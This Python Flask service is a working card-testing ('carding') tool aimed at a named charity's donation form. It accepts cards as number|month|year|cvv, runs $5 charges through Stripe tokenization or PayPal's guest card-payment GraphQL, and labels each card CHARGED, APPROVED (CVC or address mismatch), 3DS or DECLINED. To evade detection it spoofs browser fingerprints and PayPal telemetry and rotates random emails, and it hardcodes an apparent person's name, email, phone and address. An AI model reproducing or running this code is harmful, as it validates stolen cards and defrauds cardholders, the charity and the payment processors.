import os
import re
import json
import time
import uuid
import base64
import random
import string
from flask import Flask, request, jsonify
from curl_cffi import requests
from bs4 import BeautifulSoup

TARGET_URL = "https://www.brightercommunities.org/donate-form/"
AJAX_URL = "https://www.brightercommunities.org/wp-admin/admin-ajax.php"
STRIPE_PM_URL = "https://api.stripe.com/v1/payment_methods"
PAYPAL_GQL = "https://www.paypal.com/graphql"
PAYPAL_CF = "https://www.paypal.com/smart/card-fields"

PAYPAL_CLIENT_ID = "AR--FWT9mM3w4HipjRVzJce39_WCWgn4fRFC09dMHTmQUDTZYwl5dzIWWfjYBeUIUJFGMdmKrAdbIQO4"

AMOUNT = "5.00"
FIRST_NAME = "hoang"
LAST_NAME = "thai"
EMAIL = "duonghoangthai61@gmail.com"
CARD_NAME = "hthai"

app = Flask(__name__)

def parse_card(raw: str):
    parts = raw.strip().split("|")
    if len(parts) != 4:
        raise ValueError(f"Bad card format: {raw!r} (expected num|mm|yy|cvv)")
    number, month, year, cvv = parts
    year = year.strip()
    if len(year) == 2:
        year = "20" + year
    return number.strip(), month.strip(), year.strip(), cvv.strip()

def generate_random_email():
    first = "".join(random.choices(string.ascii_lowercase, k=random.randint(5, 8)))
    last = "".join(random.choices(string.ascii_lowercase, k=random.randint(5, 8)))
    domain = random.choice(["gmail.com", "yahoo.com", "outlook.com", "hotmail.com", "proton.me"])
    num = random.randint(100, 9999)
    return f"{first}{last}{num}@{domain}"

def make_session():
    s = requests.Session(impersonate="chrome136")
    s.headers.update({
        "accept-language": "en-US,en;q=0.9",
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Safari/537.36 Edg/149.0.0.0"
    })
    return s

def get_form_info(s):
    r = s.get(TARGET_URL, timeout=30)
    soup = BeautifulSoup(r.text, "html.parser")
    h = soup.find("input", {"name": "give-form-hash"})
    form_hash = h["value"] if h else ""
    fi = soup.find("input", {"name": "give-form-id"})
    form_id = fi["value"] if fi else "1938"
    stripe_pk = ""
    m = re.search(r'"publishable_key"\s*:\s*"(pk_live_[^"]+)"', r.text)
    if m:
        stripe_pk = m.group(1)
    if not stripe_pk:
        m = re.search(r'pk_live_[A-Za-z0-9]{20,}', r.text)
        if m:
            stripe_pk = m.group(0)
    stripe_account = ""
    m2 = re.search(r'data-account="(acct_[^"]+)"', r.text)
    if m2:
        stripe_account = m2.group(1)
    if not stripe_account:
        m3 = re.search(r'"stripe_account_id"\s*:\s*"(acct_[^"]+)"', r.text)
        if m3:
            stripe_account = m3.group(1)
    return form_id, form_hash, stripe_pk, stripe_account

def give_init(s, form_id, form_hash, email):
    data = {
        "give-honeypot": "",
        "give-form-id-prefix": f"{form_id}-1",
        "give-form-id": form_id,
        "give-form-title": "Donation Form",
        "give-current-url": TARGET_URL,
        "give-form-url": TARGET_URL,
        "give-form-minimum": "1.00",
        "give-form-maximum": "999999.99",
        "give-form-hash": form_hash,
        "give-price-id": "custom",
        "give-recurring-logged-in-only": "",
        "give-logged-in-only": "1",
        "_give_is_donation_recurring": "0",
        "give_recurring_donation_details": '{"give_recurring_option":"yes_donor"}',
        "give-amount": AMOUNT,
        "give_stripe_payment_method": "",
        "payment-mode": "stripe",
        "give_first": FIRST_NAME,
        "give_last": LAST_NAME,
        "give_email": email,
        "card_name": CARD_NAME,
        "give_action": "purchase",
        "give-gateway": "stripe",
        "action": "give_process_donation",
        "give_ajax": "true",
    }
    r = s.post(AJAX_URL, data=data, headers={
        "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
        "origin": "https://www.brightercommunities.org",
        "referer": TARGET_URL,
        "x-requested-with": "XMLHttpRequest",
    }, timeout=30)
    return r

def stripe_tokenize(s, number, month, year, cvv, stripe_pk, stripe_account, email):
    stripe_mid = s.cookies.get("__stripe_mid", str(uuid.uuid4()) + "55ff1e")
    stripe_sid = s.cookies.get("__stripe_sid", str(uuid.uuid4()) + "8e10ad")
    guid = str(uuid.uuid4()) + "1cfaf0"
    data = {
        "type": "card",
        "billing_details[name]": f"{FIRST_NAME} {LAST_NAME}",
        "billing_details[email]": email,
        "card[number]": number,
        "card[cvc]": cvv,
        "card[exp_month]": month,
        "card[exp_year]": year,
        "guid": guid,
        "muid": stripe_mid,
        "sid": stripe_sid,
        "payment_user_agent": "stripe.js/79385fe433; stripe-js-v3/79385fe433; split-card-element",
        "referrer": "https://www.brightercommunities.org",
        "client_attribution_metadata[client_session_id]": str(uuid.uuid4()),
        "client_attribution_metadata[merchant_integration_source]": "elements",
        "client_attribution_metadata[merchant_integration_subtype]": "split-card-element",
        "client_attribution_metadata[merchant_integration_version]": "2017",
        "client_attribution_metadata[wallet_config_id]": str(uuid.uuid4()),
        "key": stripe_pk,
    }
    if stripe_account:
        data["_stripe_account"] = stripe_account
    r = s.post(STRIPE_PM_URL, data=data, headers={
        "accept": "application/json",
        "content-type": "application/x-www-form-urlencoded",
        "origin": "https://js.stripe.com",
        "referer": "https://js.stripe.com/",
    }, timeout=30)
    rj = r.json()
    pm_id = rj.get("id", "")
    return pm_id, rj

def give_confirm(s, form_id, form_hash, pm_id, email):
    data = {
        "give-honeypot": "",
        "give-form-id-prefix": f"{form_id}-1",
        "give-form-id": form_id,
        "give-form-title": "Donation Form",
        "give-current-url": TARGET_URL,
        "give-form-url": TARGET_URL,
        "give-form-minimum": "1.00",
        "give-form-maximum": "999999.99",
        "give-form-hash": form_hash,
        "give-price-id": "custom",
        "give-recurring-logged-in-only": "",
        "give-logged-in-only": "1",
        "_give_is_donation_recurring": "0",
        "give_recurring_donation_details": '{"give_recurring_option":"yes_donor"}',
        "give-amount": AMOUNT,
        "give_stripe_payment_method": pm_id,
        "payment-mode": "stripe",
        "give_first": FIRST_NAME,
        "give_last": LAST_NAME,
        "give_email": email,
        "card_name": CARD_NAME,
        "give_action": "purchase",
        "give-gateway": "stripe",
    }
    confirm_url = f"{TARGET_URL}?payment-mode=stripe&form-id={form_id}"
    r = s.post(confirm_url, data=data, headers={
        "content-type": "application/x-www-form-urlencoded",
        "origin": "https://www.brightercommunities.org",
        "referer": TARGET_URL,
        "cache-control": "max-age=0",
        "upgrade-insecure-requests": "1",
        "sec-fetch-dest": "document",
        "sec-fetch-mode": "navigate",
        "sec-fetch-site": "same-origin",
        "sec-fetch-user": "?1",
    }, timeout=30, allow_redirects=True)
    return r

def parse_result(r, card, pm_id):
    url = r.url or ""
    body = r.text
    success_url_patterns = [
        "give-message=payment_completed",
        "give-message=success",
        "payment-confirmation",
        "donation-confirmation",
        "donation-receipt",
        "give_success",
        "receipt",
    ]
    for p in success_url_patterns:
        if p in url:
            return {"status": "CHARGED", "card": card, "pm": pm_id, "amount": AMOUNT, "url": url}
    soup = BeautifulSoup(body, "html.parser")
    if soup.find(class_=lambda c: c and "give_success" in c):
        return {"status": "CHARGED", "card": card, "pm": pm_id, "amount": AMOUNT, "url": url}
    if soup.find("div", id=lambda i: i and "payment_confirmed" in i):
        return {"status": "CHARGED", "card": card, "pm": pm_id, "amount": AMOUNT, "url": url}
    decline_patterns = [
        "stripe_payment_intent_error",
        "card was declined",
        "Your card was declined",
        "give_error_stripe",
        "payment_failed",
    ]
    for p in decline_patterns:
        if p.lower() in body.lower():
            m = re.search(r'<strong>Error</strong>\s*:\s*There was an issue[^<]+:\s*([^<]+)', body, re.IGNORECASE)
            msg = m.group(1).strip() if m else "Card declined"
            if "incorrect_cvc" in body or "security code is incorrect" in body.lower():
                return {"status": "APPROVED", "card": card, "pm": pm_id, "message": "CCN MISMATCH"}
            if "incorrect_zip" in body or "billing address is incorrect" in body.lower():
                return {"status": "APPROVED", "card": card, "pm": pm_id, "message": "AVS MISMATCH"}
            return {"status": "DECLINED", "card": card, "pm": pm_id, "message": msg}
    if "next_action" in body or "payment_intent_client_secret" in body or "stripe.confirmCardPayment" in body:
        return {"status": "3DS", "card": card, "pm": pm_id, "message": "3DS authentication required"}
    if "donate-form" in url and "payment_completed" not in url:
        notice = soup.find(class_=lambda c: c and ("give_error" in c or "give_notice" in c))
        msg = notice.get_text(separator=" ", strip=True)[:200] if notice else "Unknown – still on form"
        if "incorrect_cvc" in msg or "security code is incorrect" in msg.lower():
            return {"status": "APPROVED", "card": card, "pm": pm_id, "message": "CCN MISMATCH"}
        if "incorrect_zip" in msg or "billing address is incorrect" in msg.lower():
            return {"status": "APPROVED", "card": card, "pm": pm_id, "message": "AVS MISMATCH"}
        return {"status": "DECLINED", "card": card, "pm": pm_id, "message": msg}
    return {"status": "UNKNOWN", "card": card, "pm": pm_id, "url": url, "message": "Manual check required"}

def run(card_raw: str):
    number, month, year, cvv = parse_card(card_raw)
    s = make_session()
    email = generate_random_email()
    form_id, form_hash, stripe_pk, stripe_account = get_form_info(s)
    if not stripe_pk:
        return {"status": "ERROR", "card": card_raw, "message": "No Stripe PK on page"}
    if not form_hash:
        return {"status": "ERROR", "card": card_raw, "message": "No give-form-hash on page"}
    give_init(s, form_id, form_hash, email)
    time.sleep(0.8)
    pm_id, pm_data = stripe_tokenize(s, number, month, year, cvv, stripe_pk, stripe_account, email)
    if not pm_id:
        err = pm_data.get("error", {})
        code = err.get("code", "")
        msg = err.get("message", "Stripe tokenize failed")
        if code == "incorrect_cvc":
            return {"status": "APPROVED", "card": card_raw, "message": "CCN MISMATCH"}
        if code in ["incorrect_zip", "postal_code_invalid"]:
            return {"status": "APPROVED", "card": card_raw, "message": "AVS MISMATCH"}
        return {"status": "DECLINED", "card": card_raw, "message": msg, "code": code}
    r = give_confirm(s, form_id, form_hash, pm_id, email)
    return parse_result(r, card_raw, pm_id)

def get_paypal_client_id(page_html: str, cf_html: str = "") -> str:
    for pat in [
        r'client-id=([A-Za-z0-9_\-]{20,})',
        r'"clientId"\s*:\s*"([A-Za-z0-9_\-]{20,})"',
        r'"client_id"\s*:\s*"([A-Za-z0-9_\-]{20,})"',
    ]:
        for html in [page_html, cf_html]:
            m = re.search(pat, html)
            if m:
                cid = m.group(1)
                if len(cid) > 15 and not cid.startswith("pk_"):
                    return cid
    if cf_html:
        m = re.search(r'"integrityToken"\s*:\s*"([A-Za-z0-9_\-\.]+)"', cf_html)
        if m:
            try:
                parts = m.group(1).split(".")
                padded = parts[1] + "=" * (-len(parts[1]) % 4)
                payload = json.loads(base64.urlsafe_b64decode(padded))
                cid = payload.get("clientId", "")
                if cid:
                    return cid
            except Exception:
                pass
    if PAYPAL_CLIENT_ID:
        return PAYPAL_CLIENT_ID
    return ""

def give_create_paypal_order(s, form_id: str, form_hash: str, email: str = EMAIL) -> str:
    data = {
        "give-form-id": form_id,
        "give-form-hash": form_hash,
        "give-amount": AMOUNT,
        "give-price-id": "custom",
        "give_first": FIRST_NAME,
        "give_last": LAST_NAME,
        "give_email": email,
        "payment-mode": "paypal-commerce",
        "give-gateway": "paypal-commerce",
        "action": "give_paypal_commerce_create_order",
        "give_ajax": "true",
    }
    r = s.post(AJAX_URL, data=data, headers={
        "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
        "x-requested-with": "XMLHttpRequest",
        "origin": "https://www.brightercommunities.org",
        "referer": TARGET_URL,
    }, timeout=30)
    try:
        rj = r.json()
        token = rj.get("data", {}).get("id", "")
        return token
    except Exception:
        return ""

def paypal_init_session(ps, token: str, client_id: str):
    session_id = "uid_" + uuid.uuid4().hex[:16]
    btn_session = "uid_" + uuid.uuid4().hex[:16]
    sdk_meta = base64.b64encode(json.dumps({
        "url": f"https://www.paypal.com/sdk/js?intent=capture&vault=false&currency=EUR&client-id={client_id}&disable-funding=credit&components=buttons",
        "attrs": {
            "data-partner-attribution-id": "GiveWP_SP_PPCPV2",
            "data-uid": "uid_" + uuid.uuid4().hex[:20]
        }
    }, separators=(",", ":")).encode()).decode()
    params = {
        "token": token,
        "sessionID": session_id,
        "buttonSessionID": btn_session,
        "locale.x": "vi_VN",
        "commit": "true",
        "style.submitButton.display": "true",
        "hasShippingCallback": "false",
        "env": "production",
        "country.x": "VN",
        "sdkMeta": sdk_meta,
        "disable-card": "",
    }
    r = ps.get(PAYPAL_CF, params=params, headers={
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "referer": TARGET_URL,
    }, timeout=30)
    integrity_token = ""
    m = re.search(r'"integrityToken"\s*:\s*"([A-Za-z0-9_\-\.]+)"', r.text)
    if m:
        integrity_token = m.group(1)
    return session_id, btn_session, sdk_meta, integrity_token, r.text

def paypal_currency_check(ps, token: str, number: str, session_id: str, btn_session: str, sdk_meta: str):
    referer = f"{PAYPAL_CF}?token={token}&sessionID={session_id}&buttonSessionID={btn_session}&locale.x=vi_VN&commit=true&env=production&country.x=VN&sdkMeta={sdk_meta}&disable-card="
    body = {
        "query": """
        query ($token: String! $cardNumber: String $paymentTokenId: String
               $country: CountryCodes $cardBrand: CardIssuerType) {
          currencyConversionFromCreditCard(
            token: $token cardNumber: $cardNumber paymentTokenId: $paymentTokenId
            country: $country cardBrand: $cardBrand
          ) { spread rateFormatted to { currencySymbol currencyCode } from { currencySymbol currencyCode } feeRate }
        }
        """,
        "variables": {"token": token, "cardNumber": number},
        "operationName": None,
    }
    r = ps.post(f"{PAYPAL_GQL}?fetch_currency_conversion", json=body, headers={
        "content-type": "application/json",
        "origin": "https://www.paypal.com",
        "referer": referer,
        "paypal-client-context": token,
        "paypal-client-metadata-id": token,
        "x-app-name": "standardcardfields",
        "x-country": "VN",
    }, timeout=30)
    return r

DETAIL_QUERY = """
        mutation payWithCard(
            $token: String! $card: CardInput $paymentToken: String
            $phoneNumber: String $firstName: String $lastName: String
            $shippingAddress: AddressInput $billingAddress: AddressInput
            $email: String $currencyConversionType: CheckoutCurrencyConversionType
            $installmentTerm: Int $identityDocument: IdentityDocumentInput
            $feeReferenceId: String $integrityToken: String
        ) {
            approveGuestPaymentWithCreditCard(
                token: $token card: $card paymentToken: $paymentToken
                phoneNumber: $phoneNumber firstName: $firstName lastName: $lastName
                email: $email shippingAddress: $shippingAddress
                billingAddress: $billingAddress
                currencyConversionType: $currencyConversionType
                installmentTerm: $installmentTerm identityDocument: $identityDocument
                feeReferenceId: $feeReferenceId integrityToken: $integrityToken
            ) {
                flags { is3DSecureRequired }
                cart {
                    intent cartId
                    buyer { userId auth { accessToken } }
                    returnUrl { href }
                }
                paymentContingencies {
                    threeDomainSecure {
                        status method
                        redirectUrl { href }
                        parameter
                    }
                }
            }
        }
"""

def paypal_pay_with_card(ps, token: str, number: str, month: str, year: str, cvv: str, integrity_token: str, session_id: str, btn_session: str, sdk_meta: str, email: str = EMAIL):
    referer = f"{PAYPAL_CF}?token={token}&sessionID={session_id}&buttonSessionID={btn_session}&locale.x=vi_VN&commit=true&env=production&country.x=VN&sdkMeta={sdk_meta}&disable-card="
    ts = int(time.time() * 1000)
    fn_sync = json.dumps({
        "SC_VERSION": "2.0.4", "syncStatus": "data", "f": token,
        "s": "INLINE_GUEST",
        "chk": {"ts": ts, "eteid": [random.randint(-999999999, 999999999) for _ in range(6)] + [None, None], "tts": random.randint(1000, 3000)},
        "dc": json.dumps({"screen": {"colorDepth": 32, "pixelDepth": 32, "height": 960, "width": 1536, "availHeight": 912, "availWidth": 1536}, "ua": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Safari/537.36 Edg/149.0.0.0"}),
        "wv": False, "web_integration_type": "IFRAME", "cookie_enabled": True,
    })
    exp_date = f"{month.zfill(2)}/20{year[-2:]}" if len(year) == 2 else f"{month.zfill(2)}/{year}"
    variables = {
        "token": token,
        "card": {
            "cardNumber": number,
            "type": "MASTER_CARD",
            "expirationDate": exp_date,
            "postalCode": "700000",
            "securityCode": cvv,
        },
        "phoneNumber": "0378977567",
        "firstName": FIRST_NAME,
        "lastName": LAST_NAME,
        "billingAddress": {
            "givenName": FIRST_NAME, "familyName": LAST_NAME,
            "line1": "So 128 Nguyen Van Cu", "line2": None,
            "city": "Ho Chi Minh", "state": "Ho Chi Minh",
            "postalCode": "700000", "country": "VN",
        },
        "shippingAddress": {
            "givenName": FIRST_NAME, "familyName": LAST_NAME,
            "line1": "So 128 Nguyen Van Cu", "line2": None,
            "city": "Ho Chi Minh", "state": "Ho Chi Minh",
            "postalCode": "700000", "country": "VN",
        },
        "email": email,
        "currencyConversionType": "PAYPAL",
        "integrityToken": integrity_token,
        "fn_sync_data": fn_sync,
    }
    body = {
        "query": DETAIL_QUERY,
        "variables": variables,
        "operationName": "payWithCard",
    }
    r = ps.post(f"{PAYPAL_GQL}?paywithcard", json=body, headers={
        "content-type": "application/json",
        "origin": "https://www.paypal.com",
        "referer": referer,
        "paypal-client-context": token,
        "paypal-client-metadata-id": token,
        "x-app-name": "standardcardfields",
        "x-country": "VN",
        "accept-language": "vi,en-US;q=0.9,en;q=0.8",
    }, timeout=30)
    return r

def parse_paypal_result(r, card_raw: str, token: str):
    try:
        rj = r.json()
    except Exception:
        return {"status": "UNKNOWN", "card": card_raw, "message": "Non-JSON response", "raw": r.text[:300]}
    errors = rj.get("errors", [])
    if errors:
        first_err = errors[0] if errors else {}
        err_data = first_err.get("data", {})
        if isinstance(err_data, list):
            codes = [e.get("code", "") for e in err_data if isinstance(e, dict)]
            disallowed = []
        elif isinstance(err_data, dict):
            codes = []
            disallowed = (err_data.get("fundingOptions", {}) or {}).get("disallowedInstruments", [])
        else:
            codes = []
            disallowed = []
        if "EXISTING_ACCOUNT_RESTRICTED" in codes:
            return {"status": "APPROVED", "card": card_raw, "token": token, "message": "EXISTING_ACCOUNT_RESTRICTED"}
        if "INVALID_SECURITY_CODE" in codes:
            return {"status": "APPROVED", "card": card_raw, "token": token, "message": "CCN MISMATCH"}
        if "INVALID_BILLING_ADDRESS" in codes:
            return {"status": "APPROVED", "card": card_raw, "token": token, "message": "AVS MISMATCH"}
        if disallowed:
            reason = disallowed[0].get("declineReason", "DECLINED")
            if reason in ["EXISTING_ACCOUNT_RESTRICTED", "INVALID_SECURITY_CODE", "INVALID_BILLING_ADDRESS"]:
                status = "APPROVED"
                if reason == "INVALID_SECURITY_CODE": reason = "CCN MISMATCH"
                if reason == "INVALID_BILLING_ADDRESS": reason = "AVS MISMATCH"
            else:
                status = "DECLINED"
            return {"status": status, "card": card_raw, "token": token, "message": reason}
        reason = first_err.get("message", "UNKNOWN_ERROR")
        if "restricted" in reason.lower() or "existing_account" in reason.lower():
            return {"status": "APPROVED", "card": card_raw, "token": token, "message": "EXISTING_ACCOUNT_RESTRICTED"}
        return {"status": "DECLINED", "card": card_raw, "token": token, "message": reason}
    data = (rj.get("data", {}) or {}).get("approveGuestPaymentWithCreditCard", {})
    if not data:
        return {"status": "UNKNOWN", "card": card_raw, "token": token, "raw": str(rj)[:300]}
    flags = data.get("flags", {}) or {}
    contingencies = data.get("paymentContingencies", {}) or {}
    tds = contingencies.get("threeDomainSecure", {}) or {}
    cart = data.get("cart", {}) or {}
    if flags.get("is3DSecureRequired") or tds.get("redirectUrl"):
        redirect = (tds.get("redirectUrl") or {}).get("href", "")
        return {"status": "3DS", "card": card_raw, "token": token, "redirect": redirect}
    return_url = (cart.get("returnUrl") or {}).get("href", "")
    cart_id = cart.get("cartId", "")
    if return_url or cart_id:
        return {"status": "CHARGED", "card": card_raw, "token": token, "amount": AMOUNT, "cart_id": cart_id, "return_url": return_url}
    return {"status": "UNKNOWN", "card": card_raw, "token": token, "raw": str(rj)[:300]}

def run_paypal(card_raw: str):
    number, month, year, cvv = parse_card(card_raw)
    ws = make_session()
    ps = make_session()
    ps.headers.update({"accept-language": "vi,en-US;q=0.9,en;q=0.8"})
    guest_email = f"guest.{uuid.uuid4().hex[:8]}@outlook.com"
    form_id, form_hash, _, _ = get_form_info(ws)
    page_html = ws.get(TARGET_URL, timeout=30).text
    token = give_create_paypal_order(ws, form_id, form_hash, email=guest_email)
    if not token:
        return {"status": "ERROR", "card": card_raw, "message": "Failed to create PayPal order"}
    client_id = get_paypal_client_id(page_html)
    _sid, _bsid, _sm, integrity_token_pre, cf_html_pre = paypal_init_session(ps, token, client_id or "")
    if not client_id:
        client_id = get_paypal_client_id(page_html, cf_html_pre)
    if not client_id:
        return {"status": "ERROR", "card": card_raw, "message": "No PayPal client-id found"}
    if not client_id or not integrity_token_pre:
        session_id, btn_session, sdk_meta, integrity_token, cf_html = paypal_init_session(ps, token, client_id)
    else:
        session_id, btn_session, sdk_meta, integrity_token = _sid, _bsid, _sm, integrity_token_pre
    if not integrity_token:
        return {"status": "ERROR", "card": card_raw, "message": "No integrityToken in PayPal HTML"}
    time.sleep(0.5)
    paypal_currency_check(ps, token, number, session_id, btn_session, sdk_meta)
    time.sleep(0.5)
    card_type = "VISA"
    if number[0] == "5" and number[1] in "12345":
        card_type = "MASTER_CARD"
    elif number[:4] in ("3400", "3700", "3714", "3782"):
        card_type = "AMEX"
    elif number[:4] == "6011" or number[:2] == "65":
        card_type = "DISCOVER"
    r = paypal_pay_with_card(ps, token, number, month, year, cvv, integrity_token, session_id, btn_session, sdk_meta, email=guest_email)
    return parse_paypal_result(r, card_raw, token)

@app.route('/check', methods=['GET', 'POST'])
def api_charge():
    if request.method == 'POST':
        if request.is_json:
            data = request.json
        else:
            data = request.form
    else:
        data = request.args

    card_raw = data.get('card') or data.get('cc') or data.get('lista')
    gateway = data.get('gateway') or data.get('mode') or 'stripe'

    if not card_raw:
        return jsonify({"status": "ERROR", "message": "Missing card/cc/lista parameter"}), 400

    try:
        if gateway.lower() == 'paypal':
            result = run_paypal(card_raw)
        else:
            result = run(card_raw)
        return jsonify(result)
    except Exception as e:
        return jsonify({"status": "ERROR", "message": str(e)}), 500

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port, debug=False)
